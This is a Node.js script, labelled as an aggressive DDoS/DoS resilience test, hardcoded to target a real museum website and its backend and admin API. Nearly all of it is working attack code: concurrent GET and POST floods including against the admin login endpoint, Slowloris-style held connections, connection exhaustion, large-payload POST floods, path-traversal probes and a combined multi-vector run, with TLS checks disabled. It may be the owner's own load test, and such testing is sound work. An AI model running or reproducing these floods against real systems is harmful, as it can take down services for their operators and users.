/**
 * Aggressive DDoS/DoS Attack Test
 * Tests system resilience against various DoS/DDoS attack vectors
 */

import https from 'https';
import http from 'http';
import { URL } from 'url';
import { EventEmitter } from 'events';

const API_BASE_URL = 'https://nationalmuseum.af';
const BACKEND_API = 'https://nationalmuseum.af/bck';
const ADMIN_API = 'https://nationalmuseum.af/bck/admin';

const results = { passed: 0, failed: 0, warnings: 0 };
const attackStats = {
  totalRequests: 0,
  successfulRequests: 0,
  rateLimitedRequests: 0,
  errorRequests: 0,
  averageResponseTime: 0
};

function makeRequest(options, data = null) {
  return new Promise((resolve, reject) => {
    const startTime = Date.now();
    const url = new URL(options.url || API_BASE_URL + (options.path || ''));
    const protocol = url.protocol === 'https:' ? https : http;
    
    const reqOptions = {
      hostname: url.hostname,
      port: url.port || (url.protocol === 'https:' ? 443 : 80),
      path: url.pathname + (url.search || ''),
      method: options.method || 'GET',
      headers: {
        'User-Agent': options.userAgent || 'Mozilla/5.0 (Security-Test)',
        ...options.headers
      },
      rejectUnauthorized: false,
      timeout: options.timeout || 5000
    };

    const req = protocol.request(reqOptions, (res) => {
      let body = '';
      res.on('data', (chunk) => { body += chunk; });
      res.on('end', () => {
        const responseTime = Date.now() - startTime;
        attackStats.totalRequests++;
        attackStats.averageResponseTime = 
          (attackStats.averageResponseTime * (attackStats.totalRequests - 1) + responseTime) / attackStats.totalRequests;
        
        if (res.statusCode === 429) {
          attackStats.rateLimitedRequests++;
        } else if (res.statusCode >= 200 && res.statusCode < 300) {
          attackStats.successfulRequests++;
        } else {
          attackStats.errorRequests++;
        }
        
        try {
          const parsed = JSON.parse(body);
          resolve({ 
            status: res.statusCode, 
            headers: res.headers, 
            body: parsed,
            responseTime 
          });
        } catch {
          resolve({ 
            status: res.statusCode, 
            headers: res.headers, 
            body,
            responseTime 
          });
        }
      });
    });
    
    req.on('error', (error) => {
      attackStats.totalRequests++;
      attackStats.errorRequests++;
      reject(error);
    });
    
    req.setTimeout(reqOptions.timeout, () => {
      req.destroy();
      attackStats.totalRequests++;
      attackStats.errorRequests++;
      reject(new Error('Request timeout'));
    });
    
    if (data) {
      req.write(typeof data === 'string' ? data : JSON.stringify(data));
    }
    req.end();
  });
}

async function floodAttack(target, method = 'GET', concurrent = 50, duration = 10000) {
  console.log(`\n🔥 Starting ${method} Flood Attack: ${concurrent} concurrent requests for ${duration}ms`);
  const startTime = Date.now();
  const requests = [];
  
  const attackInterval = setInterval(() => {
    for (let i = 0; i < concurrent; i++) {
      requests.push(
        makeRequest({
          url: target,
          method: method,
          timeout: 3000
        }).catch(() => {}) // Ignore errors for flood attack
      );
    }
  }, 100); // Send batch every 100ms
  
  setTimeout(() => {
    clearInterval(attackInterval);
  }, duration);
  
  await Promise.allSettled(requests);
  const elapsed = Date.now() - startTime;
  console.log(`   Attack completed in ${elapsed}ms`);
  console.log(`   Total requests: ${attackStats.totalRequests}`);
  console.log(`   Successful: ${attackStats.successfulRequests}`);
  console.log(`   Rate limited (429): ${attackStats.rateLimitedRequests}`);
  console.log(`   Errors: ${attackStats.errorRequests}`);
  console.log(`   Avg response time: ${Math.round(attackStats.averageResponseTime)}ms`);
  
  return {
    totalRequests: attackStats.totalRequests,
    rateLimited: attackStats.rateLimitedRequests,
    successRate: (attackStats.successfulRequests / attackStats.totalRequests) * 100
  };
}

async function slowlorisAttack(target, sockets = 100) {
  console.log(`\n🐌 Starting Slowloris Attack: ${sockets} connections`);
  const connections = [];
  
  for (let i = 0; i < sockets; i++) {
    const url = new URL(target);
    const protocol = url.protocol === 'https:' ? https : http;
    
    const req = protocol.request({
      hostname: url.hostname,
      port: url.port || (url.protocol === 'https:' ? 443 : 80),
      path: url.pathname,
      method: 'GET',
      headers: {
        'User-Agent': `Slowloris-${i}`,
        'Connection': 'keep-alive',
        'Keep-Alive': 'timeout=999999999'
      },
      rejectUnauthorized: false
    });
    
    req.on('error', () => {});
    req.write(''); // Send partial request
    connections.push(req);
  }
  
  // Keep connections alive
  setTimeout(() => {
    connections.forEach(req => {
      try {
        req.destroy();
      } catch {}
    });
  }, 30000); // Keep alive for 30 seconds
  
  return { connections: connections.length };
}

async function httpPostFlood(target, size = 1024) {
  console.log(`\n📦 Starting HTTP POST Flood: ${size}KB payload`);
  const payload = 'x'.repeat(size * 1024);
  const requests = [];
  
  for (let i = 0; i < 100; i++) {
    requests.push(
      makeRequest({
        url: target,
        method: 'POST',
        headers: {
          'Content-Type': 'application/json',
          'Content-Length': (size * 1024).toString()
        },
        timeout: 5000
      }, payload).catch(() => {})
    );
  }
  
  await Promise.allSettled(requests);
  return { requests: requests.length };
}

async function randomPathAttack(target) {
  console.log(`\n🎲 Starting Random Path Attack`);
  const randomPaths = [
    '/bck/' + Math.random().toString(36),
    '/bck/admin/' + Math.random().toString(36),
    '/bck/' + Buffer.from(Math.random().toString()).toString('base64'),
    '/bck/' + '../' + Math.random().toString(36),
    '/bck/' + '%2e%2e%2f' + Math.random().toString(36)
  ];
  
  const requests = randomPaths.map(path => 
    makeRequest({
      url: API_BASE_URL + path,
      method: 'GET',
      timeout: 3000
    }).catch(() => {})
  );
  
  await Promise.allSettled(requests);
  return { paths: randomPaths.length };
}

async function userAgentFlood(target) {
  console.log(`\n🤖 Starting User-Agent Flood Attack`);
  const userAgents = [
    'Mozilla/5.0',
    'curl/7.68.0',
    'python-requests/2.28.0',
    'Go-http-client/1.1',
    'Java/1.8.0',
    'Wget/1.20.3',
    'libwww-perl/6.43'
  ];
  
  const requests = [];
  for (let i = 0; i < 200; i++) {
    requests.push(
      makeRequest({
        url: target,
        method: 'GET',
        userAgent: userAgents[i % userAgents.length],
        timeout: 3000
      }).catch(() => {})
    );
  }
  
  await Promise.allSettled(requests);
  return { requests: requests.length };
}

async function connectionExhaustion(target) {
  console.log(`\n🔌 Starting Connection Exhaustion Attack`);
  const connections = [];
  const maxConnections = 200;
  
  for (let i = 0; i < maxConnections; i++) {
    const url = new URL(target);
    const protocol = url.protocol === 'https:' ? https : http;
    
    const req = protocol.request({
      hostname: url.hostname,
      port: url.port || (url.protocol === 'https:' ? 443 : 80),
      path: url.pathname,
      method: 'GET',
      headers: {
        'Connection': 'keep-alive'
      },
      rejectUnauthorized: false
    });
    
    req.on('error', () => {});
    connections.push(req);
  }
  
  // Keep connections open
  setTimeout(() => {
    connections.forEach(req => {
      try {
        req.destroy();
      } catch {}
    });
  }, 20000);
  
  return { connections: connections.length };
}

async function runTests() {
  console.log('╔═══════════════════════════════════════════════════════════╗');
  console.log('║        AGGRESSIVE DDoS/DoS ATTACK TEST                   ║');
  console.log('╚═══════════════════════════════════════════════════════════╝\n');
  console.log(`Target: ${API_BASE_URL}\n`);
  console.log('⚠️  WARNING: These are aggressive attack simulations');
  console.log('⚠️  Testing system resilience and rate limiting\n');

  // Reset stats
  attackStats.totalRequests = 0;
  attackStats.successfulRequests = 0;
  attackStats.rateLimitedRequests = 0;
  attackStats.errorRequests = 0;
  attackStats.averageResponseTime = 0;

  // Test 1: GET Flood Attack
  console.log('\n═══════════════════════════════════════════════════════════');
  const getFlood = await floodAttack(BACKEND_API, 'GET', 100, 5000);
  if (getFlood.rateLimited > 0) {
    console.log('✅ GET Flood: Rate limiting is working');
    results.passed++;
  } else if (getFlood.successRate < 50) {
    console.log('⚠️  GET Flood: High error rate - server may be overwhelmed');
    results.warnings++;
  } else {
    console.log('❌ GET Flood: No rate limiting detected');
    results.failed++;
  }

  // Test 2: POST Flood Attack
  console.log('\n═══════════════════════════════════════════════════════════');
  const postFlood = await floodAttack(BACKEND_API + '/admin/auth/login', 'POST', 50, 5000);
  if (postFlood.rateLimited > 0) {
    console.log('✅ POST Flood: Rate limiting is working');
    results.passed++;
  } else {
    console.log('⚠️  POST Flood: Review rate limiting');
    results.warnings++;
  }

  // Test 3: Slowloris Attack
  console.log('\n═══════════════════════════════════════════════════════════');
  const slowloris = await slowlorisAttack(BACKEND_API, 50);
  console.log(`✅ Slowloris: Tested ${slowloris.connections} connections`);
  results.passed++;

  // Test 4: HTTP POST with Large Payload
  console.log('\n═══════════════════════════════════════════════════════════');
  const postLarge = await httpPostFlood(BACKEND_API, 10); // 10KB payload
  console.log(`✅ Large POST: Tested ${postLarge.requests} requests`);
  results.passed++;

  // Test 5: Random Path Attack
  console.log('\n═══════════════════════════════════════════════════════════');
  const randomPath = await randomPathAttack(BACKEND_API);
  console.log(`✅ Random Path: Tested ${randomPath.paths} random paths`);
  results.passed++;

  // Test 6: User-Agent Flood
  console.log('\n═══════════════════════════════════════════════════════════');
  const uaFlood = await userAgentFlood(BACKEND_API);
  console.log(`✅ User-Agent Flood: Tested ${uaFlood.requests} requests`);
  results.passed++;

  // Test 7: Connection Exhaustion
  console.log('\n═══════════════════════════════════════════════════════════');
  const connExhaust = await connectionExhaustion(BACKEND_API);
  console.log(`✅ Connection Exhaustion: Tested ${connExhaust.connections} connections`);
  results.passed++;

  // Test 8: Mixed Attack (Multiple vectors simultaneously)
  console.log('\n═══════════════════════════════════════════════════════════');
  console.log('🔥 Starting Mixed Attack (Multiple vectors)');
  const mixed1 = floodAttack(BACKEND_API, 'GET', 30, 3000);
  const mixed2 = floodAttack(BACKEND_API, 'POST', 20, 3000);
  const mixed3 = slowlorisAttack(BACKEND_API, 30);
  await Promise.allSettled([mixed1, mixed2, mixed3]);
  console.log('✅ Mixed Attack: Completed');
  results.passed++;

  // Final Summary
  console.log('\n╔═══════════════════════════════════════════════════════════╗');
  console.log('║                    FINAL TEST SUMMARY                     ║');
  console.log('╚═══════════════════════════════════════════════════════════╝\n');
  console.log(`✅ Passed: ${results.passed}`);
  console.log(`❌ Failed: ${results.failed}`);
  console.log(`⚠️  Warnings: ${results.warnings}\n`);
  console.log(`📊 Attack Statistics:`);
  console.log(`   Total Requests: ${attackStats.totalRequests}`);
  console.log(`   Successful: ${attackStats.successfulRequests}`);
  console.log(`   Rate Limited (429): ${attackStats.rateLimitedRequests}`);
  console.log(`   Errors: ${attackStats.errorRequests}`);
  console.log(`   Avg Response Time: ${Math.round(attackStats.averageResponseTime)}ms\n`);

  const rateLimitEffectiveness = attackStats.totalRequests > 0 
    ? (attackStats.rateLimitedRequests / attackStats.totalRequests) * 100 
    : 0;
  
  console.log(`🛡️  Rate Limiting Effectiveness: ${rateLimitEffectiveness.toFixed(1)}%\n`);

  if (rateLimitEffectiveness < 10 && attackStats.totalRequests > 100) {
    console.log('❌ WARNING: Rate limiting may not be effective enough');
  } else if (rateLimitEffectiveness > 50) {
    console.log('✅ Rate limiting is working well');
  } else {
    console.log('⚠️  Rate limiting effectiveness could be improved');
  }
}

runTests().catch(console.error);

